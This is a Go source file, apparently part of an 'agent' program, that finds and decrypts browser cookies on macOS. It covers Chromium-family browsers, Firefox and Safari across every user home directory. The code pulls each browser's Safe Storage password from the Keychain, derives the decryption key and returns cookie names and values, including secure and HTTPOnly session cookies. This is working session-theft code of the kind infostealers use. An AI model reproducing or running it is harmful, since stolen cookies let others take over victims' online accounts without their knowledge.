//go:build darwin

// language: Go, file: agent/internal/cookie/scan_darwin.go
// Descoberta e decifra no macOS. O Chromium usa a senha "Safe Storage" do
// Keychain (PBKDF2-SHA1 1003 iterações, AES-128-CBC). Firefox é texto puro.
// Safari usa o formato binário Cookies.binarycookies.
package cookie

import (
	"bytes"
	"context"
	"encoding/binary"
	"math"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"time"
)

type chromiumApp struct {
	name    string
	rel     string
	service string
}

var chromiumApps = []chromiumApp{
	{"Chrome", "Library/Application Support/Google/Chrome", "Chrome Safe Storage"},
	{"Chromium", "Library/Application Support/Chromium", "Chromium Safe Storage"},
	{"Brave", "Library/Application Support/BraveSoftware/Brave-Browser", "Brave Safe Storage"},
	{"Edge", "Library/Application Support/Microsoft Edge", "Microsoft Edge Safe Storage"},
	{"Vivaldi", "Library/Application Support/Vivaldi", "Vivaldi Safe Storage"},
	{"Opera", "Library/Application Support/com.operasoftware.Opera", "Opera Safe Storage"},
}

func homes() []string {
	var out []string
	seen := map[string]bool{}
	add := func(p string) {
		if p == "" || seen[p] || !dirExists(p) {
			return
		}
		seen[p] = true
		out = append(out, p)
	}
	if h, err := os.UserHomeDir(); err == nil {
		add(h)
	}
	if entries, err := os.ReadDir("/Users"); err == nil {
		for _, e := range entries {
			if e.IsDir() && e.Name() != "Shared" {
				add(filepath.Join("/Users", e.Name()))
			}
		}
	}
	sort.Strings(out)
	return out
}

type darwinDecryptor struct {
	key []byte
	err error
}

func newDarwinDecryptor(service string) *darwinDecryptor {
	d := &darwinDecryptor{}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	out, err := exec.CommandContext(ctx, "security", "find-generic-password", "-w", "-s", service).Output()
	if err != nil {
		d.err = errNoKey
		return d
	}
	pw := strings.TrimRight(string(out), "\r\n")
	if pw == "" {
		d.err = errNoKey
		return d
	}
	d.key = deriveKey(pw, "saltysalt", 1003, 16)
	return d
}

func (d *darwinDecryptor) decrypt(blob []byte) (string, error) {
	if d.err != nil || len(d.key) == 0 {
		return "", errNoKey
	}
	switch {
	case hasPrefix(blob, "v10"), hasPrefix(blob, "v11"):
		return chromeCBC(blob, d.key)
	case hasPrefix(blob, "v20"):
		return "", errAppBound
	default:
		return string(blob), nil
	}
}

func scan(stop <-chan struct{}, logf func(string, string, ...any), emit func(Cookie)) (int, int, int, error) {
	logf = safeLogf(logf)
	hs := homes()
	if len(hs) == 0 {
		return 0, 0, 0, errNoHome
	}
	seen := seenSet{}
	profiles, files, total := 0, 0, 0

	for _, h := range hs {
		if stopped(stop) {
			return profiles, files, total, nil
		}
		for _, app := range chromiumApps {
			root := filepath.Join(h, app.rel)
			if !dirExists(root) {
				continue
			}
			dec := newDarwinDecryptor(app.service)
			if dec.err != nil {
				logf("aviso", "%s: Keychain indisponível para %q", app.name, app.service)
			}
			for _, prof := range chromiumProfiles(root) {
				if stopped(stop) {
					return profiles, files, total, nil
				}
				for _, db := range chromiumCookieFiles(prof) {
					if !seen.first(db) {
						continue
					}
					files++
					n, err := readChrome(db, app.name, profileName(prof), dec.decrypt, emit, logf)
					if err != nil {
						logf("aviso", "%s/%s: %v", app.name, profileName(prof), err)
						continue
					}
					if n > 0 {
						profiles++
						total += n
						logf("ok", "%s/%s: %d cookies", app.name, profileName(prof), n)
					}
				}
			}
		}

		matches, _ := filepath.Glob(filepath.Join(h, "Library/Application Support/Firefox/Profiles/*/cookies.sqlite"))
		for _, db := range matches {
			if !statFile(db) || !seen.first(db) {
				continue
			}
			files++
			prof := profileName(filepath.Dir(db))
			n, err := readFirefox(db, "Firefox", prof, emit)
			if err != nil {
				logf("aviso", "Firefox/%s: %v", prof, err)
				continue
			}
			if n > 0 {
				profiles++
				total += n
				logf("ok", "Firefox/%s: %d cookies", prof, n)
			}
		}

		for _, p := range []string{
			filepath.Join(h, "Library/Cookies/Cookies.binarycookies"),
			filepath.Join(h, "Library/Containers/com.apple.Safari/Data/Library/Cookies/Cookies.binarycookies"),
		} {
			if !statFile(p) || !seen.first(p) {
				continue
			}
			files++
			n, err := readSafari(p, emit)
			if err != nil {
				logf("aviso", "Safari: %v", err)
				continue
			}
			if n > 0 {
				profiles++
				total += n
				logf("ok", "Safari: %d cookies", n)
			}
		}
	}
	return profiles, files, total, nil
}

// readSafari lê o formato binário do Safari. Best-effort: se o arquivo estiver
// protegido pelo TCC (Full Disk Access), a leitura falha e é reportada.
func readSafari(path string, emit func(Cookie)) (int, error) {
	b, err := os.ReadFile(path)
	if err != nil {
		return 0, err
	}
	if len(b) < 8 || string(b[:4]) != "cook" {
		return 0, errNoKey
	}
	pages := int(binary.BigEndian.Uint32(b[4:8]))
	if pages <= 0 || pages > 4096 {
		return 0, errNoKey
	}
	pos := 8
	sizes := make([]int, pages)
	for i := 0; i < pages; i++ {
		if pos+4 > len(b) {
			return 0, errNoKey
		}
		sizes[i] = int(binary.BigEndian.Uint32(b[pos : pos+4]))
		pos += 4
	}
	n := 0
	for _, sz := range sizes {
		if sz <= 0 || pos+sz > len(b) {
			break
		}
		page := b[pos : pos+sz]
		pos += sz
		n += parseSafariPage(page, emit)
	}
	return n, nil
}

func parseSafariPage(page []byte, emit func(Cookie)) int {
	if len(page) < 12 {
		return 0
	}
	count := int(binary.LittleEndian.Uint32(page[4:8]))
	if count <= 0 || count > 65536 || 8+count*4 > len(page) {
		return 0
	}
	n := 0
	for i := 0; i < count; i++ {
		off := int(binary.LittleEndian.Uint32(page[8+i*4 : 12+i*4]))
		if off <= 0 || off >= len(page) {
			continue
		}
		c, ok := parseSafariCookie(page[off:])
		if !ok {
			continue
		}
		emit(c)
		n++
	}
	return n
}

func parseSafariCookie(c []byte) (Cookie, bool) {
	if len(c) < 56 {
		return Cookie{}, false
	}
	flags := binary.LittleEndian.Uint32(c[8:12])
	str := func(off int) string {
		if off <= 0 || off >= len(c) {
			return ""
		}
		end := bytes.IndexByte(c[off:], 0)
		if end < 0 {
			return ""
		}
		return string(c[off : off+end])
	}
	domain := str(int(binary.LittleEndian.Uint32(c[16:20])))
	name := str(int(binary.LittleEndian.Uint32(c[20:24])))
	path := str(int(binary.LittleEndian.Uint32(c[24:28])))
	value := str(int(binary.LittleEndian.Uint32(c[28:32])))
	expiry := int64(math.Float64frombits(binary.LittleEndian.Uint64(c[40:48])))
	if expiry > 0 {
		expiry += 978307200 // época do macOS (2001-01-01)
	}
	if name == "" {
		return Cookie{}, false
	}
	return Cookie{
		Browser:  "Safari",
		Profile:  "default",
		Domain:   domain,
		Path:     firstNonEmpty(path, "/"),
		Name:     name,
		Value:    value,
		Secure:   flags&1 != 0,
		HTTPOnly: flags&4 != 0,
		Expires:  expiry,
		HostOnly: !hasDotPrefix(domain),
		Source:   "Cookies.binarycookies",
	}, true
}
